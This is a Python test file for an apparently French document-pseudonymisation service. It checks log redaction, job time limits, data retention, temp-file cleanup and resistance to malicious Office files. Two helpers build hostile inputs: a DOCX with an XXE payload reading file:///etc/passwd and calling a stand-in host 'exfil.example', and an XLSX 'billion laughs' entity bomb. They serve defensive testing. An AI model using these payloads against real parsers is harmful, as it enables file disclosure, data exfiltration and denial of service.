"""Phase 5 hardening: logs, time limit, retention, hostile files, temp files."""

import io
import logging
import zipfile
from datetime import timedelta

import docx
import openpyxl
from helpers import export, process, upload, wait_job

from datacool.db import session_factory, utcnow
from datacool.jobs.runner import register
from datacool.security.logs import RedactingFormatter

V1 = "/api/v1"


def _leaks(ctx) -> None:  # type: ignore[no-untyped-def]
    raise RuntimeError("Échec en lisant le contrat de Jean Dupont")


register("test.hardening_leak", [("leak", _leaks)])


def test_logged_exceptions_never_carry_their_message(client):
    stream = io.StringIO()
    handler = logging.StreamHandler(stream)
    handler.setFormatter(RedactingFormatter())
    logging.getLogger().addHandler(handler)
    try:
        job = client.post(f"{V1}/jobs", json={"kind": "test.hardening_leak"}).json()
        wait_job(client, job["id"])
    finally:
        logging.getLogger().removeHandler(handler)
    out = stream.getvalue()
    assert "[message masqué]" in out and "runner.py" in out
    assert "Jean Dupont" not in out and "contrat" not in out


def test_jobs_stop_at_the_duration_limit(client, project, settings, monkeypatch):
    upload(client, project["id"], "a.txt", b"Note.")
    monkeypatch.setattr(settings, "max_job_seconds", -1)
    r = client.post(f"{V1}/projects/{project['id']}/process")
    job = wait_job(client, r.json()["job_id"])
    assert job["status"] == "failed" and job["error_code"] == "time_limit_exceeded"


def test_retention_deletes_documents_and_exports_but_keeps_restoration(client, settings):
    from datacool import retention
    from datacool.context import get_context

    pid = client.post(f"{V1}/projects", json={"name": "Court terme", "retention_days": 1}).json()["id"]
    upload(client, pid, "a.txt", "Réunion avec Jean Dupont.".encode())
    process(client, pid)
    exp = export(client, pid)
    token = client.get(f"{V1}/projects/{pid}/entities").json()[0]["pseudonym"]
    with session_factory()() as s:
        assert retention.apply(s, get_context(), utcnow()) == {"documents": 0, "exports": 0}
        assert retention.apply(s, get_context(), utcnow() + timedelta(days=2)) == {"documents": 1, "exports": 1}
    assert client.get(f"{V1}/projects/{pid}/documents").json() == []
    assert not any((settings.blob_dir / pid).iterdir())  # originals, extractions, archives gone
    r = client.post(f"{V1}/projects/{pid}/restore", json={"text": token, "mapping_version": exp["mapping_version"]})
    assert r.json()["text"] == "Jean Dupont"  # the registry stays until the project is deleted


def _xxe_docx() -> bytes:
    """A DOCX whose body declares an external entity pointing at a local file and a URL."""
    buf = io.BytesIO()
    d = docx.Document()
    d.add_paragraph("PLACEHOLDER")
    d.save(buf)
    src, out = zipfile.ZipFile(io.BytesIO(buf.getvalue())), io.BytesIO()
    with zipfile.ZipFile(out, "w") as dst:
        for item in src.infolist():
            data = src.read(item)
            if item.filename == "word/document.xml":
                data = data.replace(b"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>",
                                    b'<?xml version="1.0"?><!DOCTYPE w [<!ENTITY f SYSTEM "file:///etc/passwd">'
                                    b'<!ENTITY u SYSTEM "http://exfil.example/x">]>', 1)
                data = data.replace(b"PLACEHOLDER", b"&f;&u;")
            dst.writestr(item, data)
    return out.getvalue()


def _billion_laughs_xlsx() -> bytes:
    buf = io.BytesIO()
    wb = openpyxl.Workbook()
    wb.active["A1"] = "PLACEHOLDER"
    wb.save(buf)
    src, out = zipfile.ZipFile(io.BytesIO(buf.getvalue())), io.BytesIO()
    lol = b'<!DOCTYPE l [<!ENTITY a "lollollollol">' + b"".join(
        f'<!ENTITY {chr(98 + i)} "{("&" + chr(97 + i) + ";") * 10}">'.encode() for i in range(8)) + b"]>"
    with zipfile.ZipFile(out, "w") as dst:
        for item in src.infolist():
            data = src.read(item)
            if item.filename == "xl/worksheets/sheet1.xml":
                data = data.replace(b"?>", b"?>" + lol, 1).replace(b"PLACEHOLDER", b"&i;")
            dst.writestr(item, data)
    return out.getvalue()


def test_hostile_office_files_do_not_read_files_reach_the_network_or_explode(client, project):
    pid = project["id"]
    upload(client, pid, "xxe.docx", _xxe_docx())  # the network fixture would fail on any fetch
    upload(client, pid, "lol.xlsx", _billion_laughs_xlsx())
    process(client, pid)
    statuses = {d["filename"]: d["status"] for d in client.get(f"{V1}/projects/{pid}/documents").json()}
    assert set(statuses.values()) <= {"ready", "exception"}  # processed or refused, never crashed
    for e in client.get(f"{V1}/projects/{pid}/entities").json():
        assert "root:" not in e["value"]
    files = client.get(f"{V1}/projects/{pid}/exports/{export(client, pid)['id']}/download").content
    with zipfile.ZipFile(io.BytesIO(files)) as zf:
        text = b"".join(zf.read(n) for n in zf.namelist())
    assert b"root:" not in text and b"lollollol" * 100 not in text


def test_temporary_files_are_cleaned(client, project, settings, tmp_path):
    from datacool import backup

    upload(client, project["id"], "a.txt", b"Note de Claire Moreau.")
    process(client, project["id"])
    export(client, project["id"])
    backup.verify(settings, backup.create(settings, tmp_path / "b"))
    assert list(settings.tmp_dir.iterdir()) == []
